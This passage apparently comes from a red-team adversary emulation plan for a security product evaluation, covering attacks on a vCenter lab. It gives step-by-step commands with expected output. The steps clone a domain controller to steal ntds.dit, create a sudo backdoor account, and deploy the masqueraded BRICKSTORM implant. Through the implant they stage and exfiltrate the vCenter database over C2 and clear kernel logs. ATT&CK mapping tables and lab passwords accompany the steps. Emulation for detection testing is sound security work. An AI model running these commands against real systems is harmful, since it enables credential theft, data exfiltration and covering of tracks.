- ☣️ In the vCenter UI, delete the cloned domain controller VM `ADDC Dev` by right
clicking and selecting `Delete from disk`.

- ☣️ Log out of vsphere in Kali Firefox and close the browser.

- ☣️ Return to your SSH session to the vCenter server appliance. If it timed out
due to inactivity during the previous procedures, you should have ended up back
in your SSH session to the Linux EC2 host `brachio`. If this is the case, run
the following command to SSH back into the vCenter server appliance.

  | Destination | Username | Password
  |  - | - | -
  | `192.168.122.66` | root | ATT&CKevals1

  ```bash
  ssh root@192.168.122.66
  ```

- ☣️ In your SSH session to the vCenter server appliance, run the following
command to delete the zip archive.

  ```bash
  rm -f /tmp/testing.zip
  ```

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Discovery | T1673 | Virtual Machine Discovery | Linux | `agrant` enumerates VMs in the vCenter installation | Low | Adversary views VMs in vCenter GUI | brachio (10.22.3.102) | agrant | - | [7], [9]
| Defense Evasion | T1578.002 | Modify Cloud Compute Infrastructure: Create Cloud Instance | Linux | `agrant` creates a clone of the domain controller VM | High | Adversary creates an offline clone of the domain controller VM | vcenter.islanublar.net (192.168.122.66) | agrant | - | [7], [9]
| Defense Evasion | T1578.002 | Modify Cloud Compute Infrastructure: Create Cloud Instance | Linux, ESXi | `agrant` creates a Linux VM `vami` | High | Adversary creates a staging Linux VM in vCenter | vcenter.islanublar.net (192.168.122.66) | agrant | - | [7], [9]
| Defense Evasion | T1564.006 | Hide Artifacts: Run Virtual Instance | Linux, ESXi | `agrant` runs the Linux VM `vami` | High | Adversary runs their staging Linux VM in vCenter | vcenter.islanublar.net (192.168.122.66), vami (192.168.122.184) | agrant | - | [7], [9]
| Privilege Escalation | T1548.003 | Abuse Elevation Control Mechanism: Sudo and Sudo Caching | Linux | `vami` elevates to a `root` bash shell via `sudo bash` | Medium | Adversary opens elevated bash shell via sudo | vami (192.168.122.184) | root, vami | - | -
| Credential Access | T1003.003 | OS Credential Dumping: NTDS | Linux | ntds.dit and SYSTEM registry hive are accessed via mounted drive on Linux VM | High | Adversary accesses ntds.dit and SYSTEM registry hive via mounted drive on Linux VM | vami (192.168.122.184) | root | - | [7], [9]
| Collection | T1560.001 | Archive Collected Data: Archive via Utility | Linux | Adversary executes `zip` to create `testing.zip` containing `ntds.dit` and the SYSTEM registry hive. | High | Adversary executes `zip` to create `testing.zip` containing `ntds.dit` and the SYSTEM registry hive. | vami (192.168.122.184) | root | - | [7], [9]
| Lateral Movement | T1570 | Lateral Tool Transfer | Linux | `testing.zip` is copied from the Linux guest host `vami` to the vCenter server appliance `vcenter.islanublar.net (192.168.122.66)`. | High | Adversary transfers zip archive from Linux guest to vCenter server appliance | vcenter.islanublar.net (192.168.122.66), vami (192.168.122.184) | root, root | - | [7], [9]
| Exfiltration | T1048.002 | Exfiltration Over Alternative Protocol: Exfiltration Over Asymmetric Encrypted Non-C2 Protocol | Linux | `testing.zip` is copied from the vCenter server appliance `vcenter.islanublar.net (192.168.122.66)` to the attacker machine over SCP. | Critical | Adversary exfiltrates zip archive over SCP | vcenter.islanublar.net (192.168.122.66) | root | - | [2], [7], [9]
| Command and Control | T1090.001 | Proxy: Internal Proxy | Linux | SCP connection to `vcenter.islanublar.net (192.168.122.66)` goes through proxy established on `giantsloth (10.22.2.101)`. | Critical | SCP connection to `vcenter.islanublar.net (192.168.122.66)` goes through proxy established on `giantsloth (10.22.2.101)`. | giantsloth (10.22.2.101), vcenter.islanublar.net (192.168.122.66) | root | - | [4], [7]
| Command and Control | T1090.001 | Proxy: Internal Proxy | Linux | SCP connection to `vcenter.islanublar.net (192.168.122.66)` goes through SSH tunnel between `brachio (10.22.3.102)` and `vcenter.islanublar.net (192.168.122.66)`. | Critical | SCP connection to `vcenter.islanublar.net (192.168.122.66)` goes through SSH tunnel between `brachio (10.22.3.102)` and `vcenter.islanublar.net (192.168.122.66)`. | brachio (10.22.3.102), vcenter.islanublar.net (192.168.122.66) | root | - | [4], [7]
| Defense Evasion | T1070 | Indicator Removal | Linux | The adversary-created Linux VM `vami` is deleted from vCenter | High | Adversary deletes the Linux VM that it created in vCenter | vcenter.islanublar.net (192.168.122.66) | agrant | - | [9]
| Defense Evasion | T1070 | Indicator Removal | Linux | The cloned domain controller VM is deleted from vCenter | High | Adversary deletes the domain controller VM that it cloned in vCenter | vcenter.islanublar.net (192.168.122.66) | agrant | - | [7], [9]
| Defense Evasion | T1070.004 | Indicator Removal: File Deletion | Linux | `root` deletes `/tmp/testing.zip` | High | Adversary deletes zip archive on the vCenter server appliance | vcenter.islanublar.net (192.168.122.66) | root | - | -

## Step 7 - Command & Control and Exfiltration

### Voice Track

After exfiltrating the `ntds.dit` file, the adversary creates a new local
account `vamidevuser` on the vCenter server appliance and uses it to transfer
the BRICKSTORM Golang-based backdoor on the vCenter server appliance through SCP
(through the previously created SSH tunnel and socat TCP proxy). The adversary
then uses the new local account `vamidevuser` to execute BRICKSTORM. After
delaying execution for 20 minutes, BRICKSTORM connects to the adversary's C2
server using TLS traffic tunneled through a secure websocket and masquerades as
legitimate vCenter utilities. BRICKSTORM then enumerates files on the vCenter
server appliance and then stages, compresses, and exfiltrates the vCenter
database file `data.mdb`. After exfiltration, BRICKSTORM deletes artifacts and
clears kernel logs on the system.

### Procedures

- ☣️ In your SSH session to the vCenter server appliance, run the following
commands to create a local user `vamidevuser`, add it to the sudoers group, and
set their password.

  | Destination | Password
  |  - | -
  | `passwd vamidevuser` | v4m1DEV!

  ```bash
  useradd -m -s /bin/bash vamidevuser
  usermod -aG sudo vamidevuser
  passwd vamidevuser
  ```

  - ***Expected Output***

    ```text
    New password:
    Retype new password:
    passwd: password updated successfully
    ```

- ☣️ In a bash terminal on your Kali Machine, run the following command to
transfer BRICKSTORM to the vCenter server appliance over SCP using the
previously established SSH tunnel and the newly created `vamidevuser` user.

  | Destination | Username | Password
  |  - | - | -
  | `localhost:8022` | vamidevuser | v4m1DEV!

  ```bash
  scp -P 8022 /opt/kalidev/armory_castle/Resources/payloads/Indoraptor vamidevuser@localhost:/tmp/vami-lighttpd
  ```

- ☣️ In your SSH session to the vCenter server appliance, run the following
commands one at a time to switch to the `vamidevuser` user, move BRICKSTORM to
`/etc/sysconfig`, and execute it. Wait 20 minutes for BRICKSTORM to finish its
delay prior to connecting to the C2.

  | Username | Password
  |  - | -
  | vamidevuser | v4m1DEV!

  ```bash
  su vamidevuser;
  sudo mv /tmp/vami-lighttpd /etc/sysconfig/vami-lighttpd;
  sudo /etc/sysconfig/vami-lighttpd
  ```

  - ***Expected Output***

    ```text
    # base64-encoded encrypted log output. Example:
    TDeB3xNKg8s07zFQDpUNbCNuxOAk/fJOty3Fxo3sqAADWQJNFvxuG8ngE9128fYLlx6TQzg86CPv02VHbDtm9f1yxXxzJFIGiCuh5/sF
    VguW/bLA+ww3fIle6lFLnNXUNL5NNMoKgKKWIEOAwuGWQES/CqpXnGRyF/AcGEo9VEciXbt5gQ91aBv/sG39FdMFosEIJ099NonOUE6SRQ+W1XrOqwT1+8UDlQOfkDg1
    BL2fZ3E/wmLxojPbYjExG3MssfyLO1p9G53aw6bi5Xia5vhggx7L17hKIVE+KbEBb+V2DUe53xvdGfmk8c+67wpUH4FWSTcEX2cWDgWSmAVHl/J/wDejcRm5BFyXvnQOrdJH1+RxyBjYB9CMgj5bq5/GKYxK/Q==
    r30qjwJuvSb3CAQtlDx1YKV3s46c8CyLzdDsB6/PA33iPD93erW4eaX69wUCLKGDr32nmplDRQI28y85AZbaLkkbroeYtNV3AzNIlODj7jrwFycXI3/jk2RcR3fun6jul9j5dYEkz919VHI9FKvD0P6sOg==
    0yOxa3ztNC8LRKxMvMbDuIlce+UwcNuwtfyjShMGdshU9ToOAlMSgmxjHVzhWAb2TRJx6UA1SvSNLtILmargUMQ9vbE4
    Mn3fj4VVCCJ/6mwceXsjbxAvs1l5EI4MUQ3wyC+L6dYfS65s6aSvMLjqNFG0pcxPmpjYdAkY1X68RQJG/YCnKOXQLMY4smbVSGqwSUqvftt5wuxIxbVNUgX2WkEvRwymLb+MWt3WwTV8iDiCcfRz
    ```

- ☣️ Switch to your C2 terminal in Kali and verify that a new BRICKSTORM session
was created with ID `f1c5cfb3f2bddc8c4b3d849cfae6a1a7`

- 📸 Screenshot the following items:
  - 📕 Adversary output

- ☣️ Switch to SSH session to the vCenter server appliance, where you are
currently running in the `vamidevuser` user context. Run the `exit` command to
exit the user session and return to the `root` user context. This is required
for BRICKSTORM to delete the newly created `vamidevuser` user account at the end
of this step.

- ☣️ Open a new bash terminal in Kali and name it `BRICKSTORM tasking`. Run the
following command to task BRICKSTORM to create a staging directory.

  ```bash
  cd /opt/kalidev/armory_castle/Resources/controlServer
  python3 ./evalsC2client.py --set-task f1c5cfb3f2bddc8c4b3d849cfae6a1a7 '{"id":92, "endpoint":"mkdir", "filepath":"/tmp/vmware-sbinx"}'
  ```

  - ***Expected Output***

    ```text
       [TASK] 2026/07/10 19:48:46 ok
    ```

- ☣️ In the same BRICKSTORM tasking bash terminal, run the following command to
task BRICKSTORM to enumerate the `/storage/db/vmware-vmdir/` directory.

  ```bash
  python3 ./evalsC2client.py --set-task f1c5cfb3f2bddc8c4b3d849cfae6a1a7 '{"id":92, "endpoint":"list-dir", "filepath":"/storage/db/vmware-vmdir/"}'
  ```

  - ***Expected Output***

    ```text
       [TASK] 2026/07/10 19:49:16 data.mdb
    lock.mdb
    ```

- ☣️ In the same BRICKSTORM tasking bash terminal, run the following command to
task BRICKSTORM to copy the vCenter database file to the staging directory

  ```bash
  python3 ./evalsC2client.py --set-task f1c5cfb3f2bddc8c4b3d849cfae6a1a7 '{"id":20, "args":"cp /storage/db/vmware-vmdir/data.mdb /tmp/vmware-sbinx/data.mdb"}'
  ```

  - ***Expected Output***

    ```text
       [TASK] 2026/07/10 19:49:46
    ```

- ☣️ In the same BRICKSTORM tasking bash terminal, run the following command to
task BRICKSTORM to compress the staging directory.

  ```bash
  python3 ./evalsC2client.py --set-task f1c5cfb3f2bddc8c4b3d849cfae6a1a7 '{"id":20, "args":"zip -r /tmp/vami-root89832.zip /tmp/vmware-sbinx/"}'
  ```

  - ***Expected Output***

    ```text
       [TASK] 2026/07/10 19:50:16   adding: tmp/vmware-sbinx/ (stored 0%)
    adding: tmp/vmware-sbinx/data.mdb (deflated 81%)
    ```

- ☣️ In the same BRICKSTORM tasking bash terminal, run the following command to
task BRICKSTORM to exfiltrate the archive over the C2 channel.

  ```bash
  python3 ./evalsC2client.py --set-task f1c5cfb3f2bddc8c4b3d849cfae6a1a7 '{"id":92, "endpoint":"get-file", "filepath":"/tmp/vami-root89832.zip"}'
  ```

  - ***Expected Output***

    ```text
       [TASK] 2026/07/10 19:50:46 done
    ```

- ☣️ In a new bash terminal in kali, confirm the file exfiltration was successful.

  ```bash
  ls -la /opt/kalidev/armory_castle/Resources/controlServer/files/vami-root89832.zip
  ```

  - ***Expected Output***

    ```text
    -rw-r--r-- 1 root root 4142912 Jul 10 19:50 /opt/kalidev/armory_castle/Resources/controlServer/files/vami-root89832.zip
    ```

- ☣️ In BRICKSTORM tasking bash terminal, run the following command to task
BRICKSTORM to delete the staging directory.

  ```bash
  python3 ./evalsC2client.py --set-task f1c5cfb3f2bddc8c4b3d849cfae6a1a7 '{"id":92, "endpoint":"delete-dir", "filepath":"/tmp/vmware-sbinx"}'
  ```

  - ***Expected Output***

    ```text
       [TASK] 2026/07/10 19:51:16 ok
    ```

- ☣️ In the same BRICKSTORM tasking bash terminal, run the following command to
task BRICKSTORM to delete the zip archive.

  ```bash
  python3 ./evalsC2client.py --set-task f1c5cfb3f2bddc8c4b3d849cfae6a1a7 '{"id":92, "endpoint":"delete-file", "filepath":"/tmp/vami-root89832.zip"}'
  ```

  - ***Expected Output***

    ```text
       [TASK] 2026/07/10 19:51:46 ok
    ```

- ☣️ In the same BRICKSTORM tasking bash terminal, run the following command to
task BRICKSTORM to delete the `vamidevuser` local user account.

  ```bash
  python3 ./evalsC2client.py --set-task f1c5cfb3f2bddc8c4b3d849cfae6a1a7 '{"id":20, "args":"userdel -r vamidevuser"}'
  ```

  - ***Expected Output***

    ```text
       [TASK] 2026/07/14 17:54:49 userdel: vamidevuser mail spool (/var/mail/vamidevuser) not found
    ```

- ☣️ In the same BRICKSTORM tasking bash terminal, run the following command to
task BRICKSTORM to clear kernel logs using dmesg.

  ```bash
  python3 ./evalsC2client.py --set-task f1c5cfb3f2bddc8c4b3d849cfae6a1a7 '{"id":20, "args":"dmesg -C"}'
  ```

  - ***Expected Output***

    ```text
       [TASK] 2026/07/10 19:52:46
    ```

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Persistence | T1136.001 | Create Account: Local Account | Linux | root creates new local account `vamidevuser`. | Critical | Adversary creates new local account `vamidevuser` | vcenter.islanublar.net (192.168.122.66) | vamidevuser, root | - | [7]
| Privilege Escalation | T1098.007 | Account Manipulation: Additional Local or Domain Groups | Linux | root adds new local account `vamidevuser` to the sudoers group. | Medium | Adversary adds new local account `vamidevuser` to the sudoers group | vcenter.islanublar.net (192.168.122.66) | vamidevuser, root | - | [7]
| Command and Control | T1105 | Ingress Tool Transfer | Linux | BRICKSTORM is transferred to the vCenter server appliance `brachio (10.22.3.102)` as `vami-lighttpd` over SCP. | Critical | Adversary ingresses BRICKSTORM over SCP | vcenter.islanublar.net (192.168.122.66) | vamidevuser | - | [2], [4], [7]
| Defense Evasion | T1036.005 | Masquerading: Match Legitimate Resource Name or Location | Linux | BRICKSTORM masquerades itself using a legitimate vCenter program name `vami-lighttpd`. | High | Adversary names BRICKSTORM after a legitimate vCenter program `vami-lighttpd`. | vcenter.islanublar.net (192.168.122.66) | vamidevuser | - | [2]
| Defense Evasion | T1027 | Obfuscated Files or Information | Linux | `vami-lighttpd` is an obfuscated Golang executable. | High | Adversary obfuscates `vami-lighttpd` using Garble. | vcenter.islanublar.net (192.168.122.66) | vamidevuser | - | [7], [9]
| Defense Evasion | T1070.010 | Indicator Removal: Relocate Malware | Linux | `/tmp/vami-lighttpd` is moved to `/etc/sysconfig/vami-lighttpd` | High | Adversary relocates BRICKSTORM to the `/etc/sysconfig/` directory | vcenter.islanublar.net (192.168.122.66) | root | - | [1]
| Defense Evasion | T1678 | Delay Execution | Linux | `vami-lighttpd` delays execution by sleeping. | High | BRICKSTORM delays execution prior to connecting to C2 server `youdidntsaythemagicword.net` | vcenter.islanublar.net (192.168.122.66) | root | [delay execution](../Resources/brickstorm/main.go#L28) | [7], [9]
| Defense Evasion | T1036.004 | Masquerading: Masquerade Task or Service | Linux | BRICKSTORM masquerades as legitimate vCenter process `vami-lighttpd`. | High | Adversary names BRICKSTORM after a legitimate vCenter process `vami-lighttpd`. | vcenter.islanublar.net (192.168.122.66) | vamidevuser | - | [1], [2], [7]
| Persistence | T1543 | Create or Modify System Process | Linux | `vami-lighttpd` creates a new child process that takes over for the parent when not running in intended state | Critical | BRICKSTORM creates a new child process that takes over for the parent when not running in intended state | vcenter.islanublar.net (192.168.122.66) | root | [main_startNew](../Resources/brickstorm/main.go#L58-L116) | [1]
| Defense Evasion | T1070.010 | Indicator Removal: Relocate Malware | Linux | `vami-lighttpd` copies self to a different directory if not running in intended state | High | BRICKSTORM copies self to a different directory if not running in intended state | vcenter.islanublar.net (192.168.122.66) | root | [main_startNew](../Resources/brickstorm/main.go#L58-L116), [CopySelf](../Resources/brickstorm/util/util.go#L21-L55) | [1], [4]
| Command and Control | T1071.001 | Application Layer Protocol: Web Protocols | Linux | `vami-lighttpd` sends an HTTPS request to `86.109.15.36:443/api` (`youdidntsaythemagicword.net`). | Critical | BRICKSTORM sends initial handshake to C2 `youdidntsaythemagicword.net` over HTTPS. | vcenter.islanublar.net (192.168.122.66) | root | [ConnectSocket](../Resources/brickstorm/wssotp/comms/comms.go#L75-L147) | [8], [9]
| Command and Control | T1573.002 | Encrypted Channel: Asymmetric Cryptography | Linux | `vami-lighttpd` communicates with `86.109.15.36:443` (`youdidntsaythemagicword.net`) over TLS. | Critical | BRICKSTORM communicates with C2 `youdidntsaythemagicword.net` over TLS. | vcenter.islanublar.net (192.168.122.66) | root | [ConnectSocket](../Resources/brickstorm/wssotp/comms/comms.go#L75-L147) | [8], [9]
| Command and Control | T1071.001 | Application Layer Protocol: Web Protocols | Linux | `vami-lighttpd` upgrades TLS connection to a secure websocket connection. | Critical | BRICKSTORM switches to a secure websocket connection to C2 | vcenter.islanublar.net (192.168.122.66) | root | [ConnectSocket](../Resources/brickstorm/wssotp/comms/comms.go#L75-L147) | [4], [8]
| Command and Control | T1572 | Protocol Tunneling | Linux | `vami-lighttpd` tunnels TLS within the websocket connection to `86.109.15.36:443` (`youdidntsaythemagicword.net`). | Critical | BRICKSTORM tunnels TLS within its websocket connection to the C2 server. | vcenter.islanublar.net (192.168.122.66) | root | [ConnectSocket](../Resources/brickstorm/wssotp/comms/comms.go#L75-L147) | [8]
| Command and Control | T1572 | Protocol Tunneling | Linux | `vami-lighttpd` tunnels TLS traffic within additional TLS traffic. | Critical | BRICKSTORM tunnels TLS traffic within additional TLS traffic. | vcenter.islanublar.net (192.168.122.66) | root | [ConnectSocket](../Resources/brickstorm/wssotp/comms/comms.go#L75-L147) | [8]
| Collection | T1074.001 | Data Staged: Local Data Staging | Linux | `vami-lighttpd` creates staging directory `/tmp/vmware-sbinx`. | High | BRICKSTORM creates staging directory `/tmp/vmware-sbinx` | vcenter.islanublar.net (192.168.122.66) | root | [MakeDir](../Resources/brickstorm/wssotp/pkg/webserver/webserver.go#L263-L288) | [7], [8], [9]
| Execution | T1059.004 | Command and Scripting Interpreter: Unix Shell | Linux | `vami-lighttpd` executes commands via `/bin/sh` | Medium | BRICKSTORM executes commands via `/bin/sh` | vcenter.islanublar.net (192.168.122.66) | root | [RunShellCommand](../Resources/brickstorm/wssotp/pkg/exec/exec.go#L21-L28) | [4]
| Discovery | T1083 | File and Directory Discovery | Linux | `vami-lighttpd` enumerates `/storage/db/vmware-vmdir/`. | Low | BRICKSTORM enumerates `/storage/db/vmware-vmdir/` | vcenter.islanublar.net (192.168.122.66) | root | [ListDir](../Resources/brickstorm/wssotp/pkg/webserver/webserver.go#L84-L115) | [1], [7], [8], [9]
| Credential Access | T1552.001 | Unsecured Credentials: Credentials In Files | Linux | `vami-lighttpd` copies `/storage/db/vmware-vmdir/data.mdb` to `/tmp/vmware-sbinx`. | High | BRICKSTORM stages database file `/storage/db/vmware-vmdir/data.mdb` | vcenter.islanublar.net (192.168.122.66) | root | [RunCommandNoContext](../Resources/brickstorm/wssotp/pkg/exec/exec.go#L42-L54) | [1], [7], [8], [9]
| Collection | T1074.001 | Data Staged: Local Data Staging | Linux | `vami-lighttpd` copies files to staging directory `/tmp/vmware-sbinx`. | High | BRICKSTORM copies files to staging directory `/tmp/vmware-sbinx` | vcenter.islanublar.net (192.168.122.66) | root | [RunCommandNoContext](../Resources/brickstorm/wssotp/pkg/exec/exec.go#L42-L54) | [1], [7], [8], [9]
| Collection | T1560.001 | Archive Collected Data: Archive via Utility | Linux | `vami-lighttpd` executes `zip` to create `/tmp/vami-root89832.zip` containing the `data.mdb` file. | High | BRICKSTORM executes `zip` to compress the `data.mdb` file. | vcenter.islanublar.net (192.168.122.66) | root | [RunCommandNoContext](../Resources/brickstorm/wssotp/pkg/exec/exec.go#L42-L54) | [2]
| Command and Control | T1041 | Exfiltration Over C2 Channel | Linux | `vami-lighttpd` exfiltrates `/tmp/vami-root89832.zip` over the C2 channel. | Critical | BRICKSTORM exfiltrates the zip archive. | vcenter.islanublar.net (192.168.122.66) | root | [GetFile](../Resources/brickstorm/wssotp/pkg/webserver/webserver.go#L130-L168) | [1], [2], [7], [8], [9]
| Defense Evasion | T1070.004 | Indicator Removal: File Deletion | Linux | `vami-lighttpd` deletes `/tmp/vmware-sbinx` | High | BRICKSTORM deletes the staging directory. | vcenter.islanublar.net (192.168.122.66) | root | [DeleteDir](../Resources/brickstorm/wssotp/pkg/webserver/webserver.go#L183-L208) | [2]
| Defense Evasion | T1070.004 | Indicator Removal: File Deletion | Linux | `vami-lighttpd` deletes `/tmp/vami-root89832.zip` | High | BRICKSTORM deletes the zip archive. | vcenter.islanublar.net (192.168.122.66) | root | [DeleteFile](../Resources/brickstorm/wssotp/pkg/webserver/webserver.go#L223-L248) | [2]
| Impact | T1531 | Account Access Removal | Linux | `vami-lighttpd` deletes the `vamidevuser` user account | High | BRICKSTORM  deletes the `vamidevuser` user account | vcenter.islanublar.net (192.168.122.66) | root, vamidevuser | [RunCommandNoContext](../Resources/brickstorm/wssotp/pkg/exec/exec.go#L42-L54) | [7]
| Defense Evasion | T1070.002 | Indicator Removal: Clear Linux or Mac System Logs | Linux | `vami-lighttpd` executes `dmesg` to clear kernel logs | High | BRICKSTORM clears kernel logs using `dmesg`. | vcenter.islanublar.net (192.168.122.66) | root | [RunCommandNoContext](../Resources/brickstorm/wssotp/pkg/exec/exec.go#L42-L54) | [2]

## End of Scenario

### Voice Track

Perform the following steps to tear down the ARMORY CASTLE scenario.

### Procedures

- On the Windows jumpbox `jumpbox (11.11.110.37)`, return to your Guacamole
session to the Linux workstation. Log out of vSphere and close the browser.
Close all other windows and log out of the Linux workstation. When the Guacamole
disconnected page appears, log out of Guacamole and close the browser tab.

- On the Windows jumpbox `jumpbox (11.11.110.37)`, sign out of the SSO dashboard
and close Edge. Close all other open windows and sign out of the jumpbox

- Return to your Kali RDP session, navigate to the terminal tab running the C2
server and terminate it via 'ctrl+c'. Then run the following command to copy the
logs to the appropriate folder in the red team S3 bucket:

  ```bash
  aws s3 cp /opt/kalidev/armory_castle/Resources/controlServer/logs.txt s3://evals-red-storage/er8/default_vendor/armory_castle_$(date +"%Y%m%d")/c2_logs_$(date +"%Y%m%d").txt
  ```

- In a Kali bash terminal, run the following command to kill any running local
socat processes.

  | Password
  |  -
  | Atrocious-Cathedral

  ```bash
  sudo killall -9 socat
  ```

- In each Kali bash terminal, enter the `exit` command until the tabs close. This
will sign out of of any reverse shells and SSH sessions. Then sign out of Kali.
